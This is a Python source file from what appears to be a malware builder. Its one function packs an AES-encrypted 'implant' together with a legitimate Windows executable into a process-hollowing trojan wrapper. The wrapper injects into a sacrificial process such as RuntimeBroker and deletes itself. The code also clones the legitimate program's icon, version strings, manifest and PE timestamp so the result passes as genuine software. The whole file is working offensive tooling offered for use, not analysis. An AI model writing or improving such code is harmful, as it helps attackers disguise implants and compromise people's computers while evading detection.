import struct
import subprocess
from pathlib import Path

from .constants import COMPILERS, jinja_env
from .crypter import _aes_encrypt_payload, _format_c_byte_array
from .pe_utils import _extract_pe_resources


def build_hollowing_wrapper(legit_exe_path: Path, implant_exe_path: Path, config: dict) -> Path | None:
    target_os = config.get("target", {}).get("os", "windows")
    target_arch = config.get("target", {}).get("arch", "x64")
    if target_os != "windows":
        return None

    trojan = config.get("trojan", {}) or {}

    build_dir = implant_exe_path.parent
    hollow_dir = build_dir / "hollowing"
    hollow_dir.mkdir(exist_ok=True)

    legit_data = legit_exe_path.read_bytes()
    implant_data = implant_exe_path.read_bytes()

    legit_ct, legit_key, legit_iv = _aes_encrypt_payload(legit_data)
    implant_ct, implant_key, implant_iv = _aes_encrypt_payload(implant_data)

    (hollow_dir / "legit.bin").write_bytes(legit_ct)
    (hollow_dir / "implant.bin").write_bytes(implant_ct)

    if target_arch == "x86":
        objcopy = "i686-w64-mingw32-objcopy"
        bfd_arch = "i386"
        bfd_target = "pe-i386"
    else:
        objcopy = "x86_64-w64-mingw32-objcopy"
        bfd_arch = "i386:x86-64"
        bfd_target = "pe-x86-64"

    obj_files = []
    for blob_name, prefix in [("legit.bin", "legit"), ("implant.bin", "implant")]:
        obj_name = f"{prefix}_data.o"
        cmd = [
            objcopy,
            "-I", "binary",
            "-O", bfd_target,
            "-B", bfd_arch,
            "--rename-section", ".data=.data,CONTENTS,ALLOC,LOAD,DATA",
            blob_name,
            obj_name,
        ]
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=60,
                           cwd=str(hollow_dir))
        if r.returncode != 0:
            (build_dir / "hollowing_error.log").write_text(
                f"objcopy failed for {blob_name}:\n{' '.join(cmd)}\n\nSTDERR:\n{r.stderr}")
            return None
        obj_files.append(str(hollow_dir / obj_name))

    ctx = {
        "legit_len":    len(legit_ct),
        "legit_key":    _format_c_byte_array(legit_key),
        "legit_iv":     _format_c_byte_array(legit_iv),
        "legit_name":   trojan.get("legit_exe_name", legit_exe_path.name),
        "implant_len":  len(implant_ct),
        "implant_key":  _format_c_byte_array(implant_key),
        "implant_iv":   _format_c_byte_array(implant_iv),
        "sacrificial":  trojan.get("sacrificial_process", "RuntimeBroker"),
        "self_delete":  trojan.get("self_delete", True),
    }

    tmpl = jinja_env.get_template("trojan_hollowing.c.j2")
    wrapper_src = hollow_dir / "wrapper.c"
    wrapper_src.write_text(tmpl.render(**ctx))

    for ext in ["c", "h"]:
        pu_tmpl = jinja_env.get_template(f"proc_utils.{ext}.j2")
        (hollow_dir / f"proc_utils.{ext}").write_text(pu_tmpl.render(**ctx))

    res_info = _extract_pe_resources(legit_exe_path, hollow_dir)
    vi = res_info.get("version_info", {})

    version_quad = vi.get("_file_version_quad", "1,0,0,0")
    product_quad = vi.get("_product_version_quad", "1,0,0,0")
    company      = vi.get("CompanyName", "")
    description  = vi.get("FileDescription", "")
    file_ver_str = vi.get("FileVersion", "1.0.0.0")
    internal     = vi.get("InternalName", legit_exe_path.stem)
    copyright_   = vi.get("LegalCopyright", "")
    orig_name    = vi.get("OriginalFilename", legit_exe_path.name)
    prod_name    = vi.get("ProductName", "")
    prod_ver_str = vi.get("ProductVersion", "1.0.0.0")

    rc_lines = ['#include <winver.h>\n']

    icon_path = res_info.get("icon_path")
    if icon_path and icon_path.exists():
        rc_lines.append(f'1 ICON "{icon_path.name}"\n')

    rc_lines.append(f'''
VS_VERSION_INFO VERSIONINFO
FILEVERSION    {version_quad}
PRODUCTVERSION {product_quad}
FILEFLAGSMASK  0x3fL
FILEFLAGS      0x0L
FILEOS         VOS_NT_WINDOWS32
FILETYPE       VFT_APP
FILESUBTYPE    VFT2_UNKNOWN
BEGIN
    BLOCK "StringFileInfo"
    BEGIN
        BLOCK "040904b0"
        BEGIN
            VALUE "CompanyName",      "{company}"
            VALUE "FileDescription",  "{description}"
            VALUE "FileVersion",      "{file_ver_str}"
            VALUE "InternalName",     "{internal}"
            VALUE "LegalCopyright",   "{copyright_}"
            VALUE "OriginalFilename", "{orig_name}"
            VALUE "ProductName",      "{prod_name}"
            VALUE "ProductVersion",   "{prod_ver_str}"
        END
    END
    BLOCK "VarFileInfo"
    BEGIN
        VALUE "Translation", 0x0409, 0x04B0
    END
END
''')

    rc_lines.append('\n1 RT_MANIFEST MANIFEST.xml\n')
    manifest_xml = f'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">
  <assemblyIdentity type="win32" name="{internal}" version="{file_ver_str}" processorArchitecture="amd64"/>
  <trustInfo xmlns="urn:schemas-microsoft-com:asm.v3">
    <security><requestedPrivileges>
      <requestedExecutionLevel level="asInvoker" uiAccess="false"/>
    </requestedPrivileges></security>
  </trustInfo>
  <compatibility xmlns="urn:schemas-microsoft-com:compatibility.v1">
    <application>
      <supportedOS Id="{{8e0f7a12-bfb3-4fe8-b9a5-48fd50a15a9a}}"/>
      <supportedOS Id="{{1f676c76-80e1-4239-95bb-83d0f6d0da78}}"/>
      <supportedOS Id="{{4a2f28e3-53b9-4441-ba9c-d69d4a4a6e38}}"/>
      <supportedOS Id="{{35138b9a-5d96-4fbd-8e2d-a2440225f93a}}"/>
      <supportedOS Id="{{e2011457-1546-43c5-a5fe-008deee3d3f0}}"/>
    </application>
  </compatibility>
</assembly>'''
    (hollow_dir / "MANIFEST.xml").write_text(manifest_xml)

    rc_path = hollow_dir / "resources.rc"
    rc_path.write_text("\n".join(rc_lines))

    compiler_info = COMPILERS.get((target_os, target_arch))
    if not compiler_info:
        return None

    cc = compiler_info["cc"]
    windres = cc.replace("gcc", "windres")
    res_path = hollow_dir / "resources.res"

    rc_cmd = [windres, str(rc_path), "-O", "coff", "-o", str(res_path)]
    rc_result = subprocess.run(rc_cmd, capture_output=True, text=True, timeout=60,
                               cwd=str(hollow_dir))
    res_file = str(res_path) if rc_result.returncode == 0 else None

    name = config.get("name", "implant")
    out_path = hollow_dir / f"{name}{compiler_info['ext']}"

    cmd = [
        cc,
        "-O2", "-s",
        "-mwindows",
        str(wrapper_src),
        str(hollow_dir / "proc_utils.c"),
    ] + obj_files
    if res_file:
        cmd.append(res_file)
    cmd += [
        "-o", str(out_path),
        "-lbcrypt", "-lshell32", "-lole32",
    ]

    result = subprocess.run(cmd, capture_output=True, text=True, timeout=300)
    if result.returncode != 0:
        (build_dir / "hollowing_error.log").write_text(
            f"Command: {' '.join(cmd)}\n\nSTDOUT:\n{result.stdout}\n\nSTDERR:\n{result.stderr}")
        return None

    try:
        legit_data_raw = legit_exe_path.read_bytes()
        pe_offset = struct.unpack_from("<I", legit_data_raw, 0x3C)[0]
        legit_ts = struct.unpack_from("<I", legit_data_raw, pe_offset + 8)[0]
        out_data = bytearray(out_path.read_bytes())
        out_pe_offset = struct.unpack_from("<I", out_data, 0x3C)[0]
        struct.pack_into("<I", out_data, out_pe_offset + 8, legit_ts)
        out_path.write_bytes(bytes(out_data))
    except Exception:
        pass

    return out_path
